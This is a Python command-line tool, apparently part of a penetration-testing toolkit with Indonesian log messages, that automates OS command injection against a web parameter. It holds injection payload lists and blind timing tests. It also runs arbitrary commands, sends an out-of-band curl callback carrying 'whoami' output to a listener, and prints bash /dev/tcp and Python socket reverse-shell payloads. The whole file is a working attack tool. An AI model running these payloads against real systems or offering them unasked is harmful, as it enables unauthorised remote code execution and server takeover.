#!/usr/bin/env python3
"""offensive-rce - command injection engine.

In-band, blind-time and out-of-band command injection against one parameter.
Extracts real output when it comes back, and proves blind execution with a sleep
or a callback to your listener.
"""
import argparse
import os
import sys
import time
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

PAYLOADS = [
    ";{c}", "|{c}", "||{c}", "&&{c}", "`{c}`", "$({c})", "%0a{c}", "%0d%0a{c}",
    "';{c}", "\";{c}", "'|{c}", "|{c}|", "&{c}&", "%0a{c}%0a",
]

TIME_PAYLOADS = [";sleep {t}", "|sleep {t}", "$(sleep {t})", "`sleep {t}`",
                 ";ping -c {t} 127.0.0.1", "& timeout /t {t}"]


def build(url, payload):
    if "FUZZ" in url:
        return url.replace("FUZZ", urllib.parse.quote(payload, safe=""))
    base, qs = url.split("?", 1)
    params = dict(urllib.parse.parse_qsl(qs))
    for k in params:
        params[k] = payload
    return base + "?" + urllib.parse.urlencode(params)


def run(a):
    log.banner("command injection")
    if not a.url:
        log.err("--url dengan FUZZ atau ?cmd=1")
        return 1

    baseline = net.get(build(a.url, "echo"), timeout=a.timeout)
    log.info(f"baseline {baseline.status} {baseline.length}b")

    marker = f"mred{a.seed}"
    found = []

    for tpl in PAYLOADS:
        payload = tpl.format(c=f"echo {marker}")
        r = net.get(build(a.url, payload), timeout=a.timeout)
        if marker in r.text:
            log.ok(f"IN-BAND {payload!r} -> marker terlihat")
            found.append(("inband", payload))
            # ambil output perintah asli
            ex = net.get(build(a.url, tpl.format(c=a.cmd)), timeout=a.timeout)
            out = ex.text
            idx = out.find(marker)
            log.raw("    output: " + out[:200].replace("\n", " "))
            if a.evidence:
                log.evidence(a.evidence, "rce.jsonl",
                             {"url": a.url, "payload": payload, "cmd": a.cmd})
            break

    if not found:
        log.info("in-band nol; uji blind time-based")
        for tpl in TIME_PAYLOADS:
            payload = tpl.format(t=a.delay)
            t0 = time.time()
            r = net.get(build(a.url, payload), timeout=a.timeout + a.delay + 5)
            dt = time.time() - t0
            if r.status and dt >= a.delay - 0.5:
                r2 = net.get(build(a.url, payload), timeout=a.timeout + a.delay + 5)
                dt2 = time.time() - t0
                if dt2 >= a.delay - 0.5:
                    log.ok(f"BLIND {payload!r} -> {dt:.1f}s konsisten")
                    found.append(("blind", payload))
                    break

    if not found and a.callback:
        log.info(f"uji OOB -> {a.callback}")
        payload = f";curl {a.callback}/$(whoami)"
        r = net.get(build(a.url, payload), timeout=a.timeout)
        log.info(f"request terkirim (status {r.status}); cek listener lo")

    if a.revshell:
        log.info("payload reverse shell untuk parameter ini")
        for p in (f";bash -c 'bash -i >& /dev/tcp/{a.revshell}/4444 0>&1'",
                  f"|python3 -c 'import socket,subprocess,os;s=socket.socket();"
                  f"s.connect((\"{a.revshell}\",4444));os.dup2(s.fileno(),0);"
                  f"os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
                  f"subprocess.call([\"/bin/sh\",\"-i\"])'"):
            log.raw("    " + p)

    if not found:
        log.warn("nol eksekusi; cek encoding, WAF, atau parameter lain")
    if a.evidence and found:
        log.save(a.evidence, "rce.txt", "\n".join("\t".join(f) for f in found))
    return 0


def add_args(p):
    p.add_argument("--url", default="")
    p.add_argument("--cmd", default="id")
    p.add_argument("--delay", type=int, default=5)
    p.add_argument("--seed", default="77")
    p.add_argument("--callback", default="", help="host listener untuk OOB")
    p.add_argument("--revshell", default="", help="lhost untuk payload shell")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_rce", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
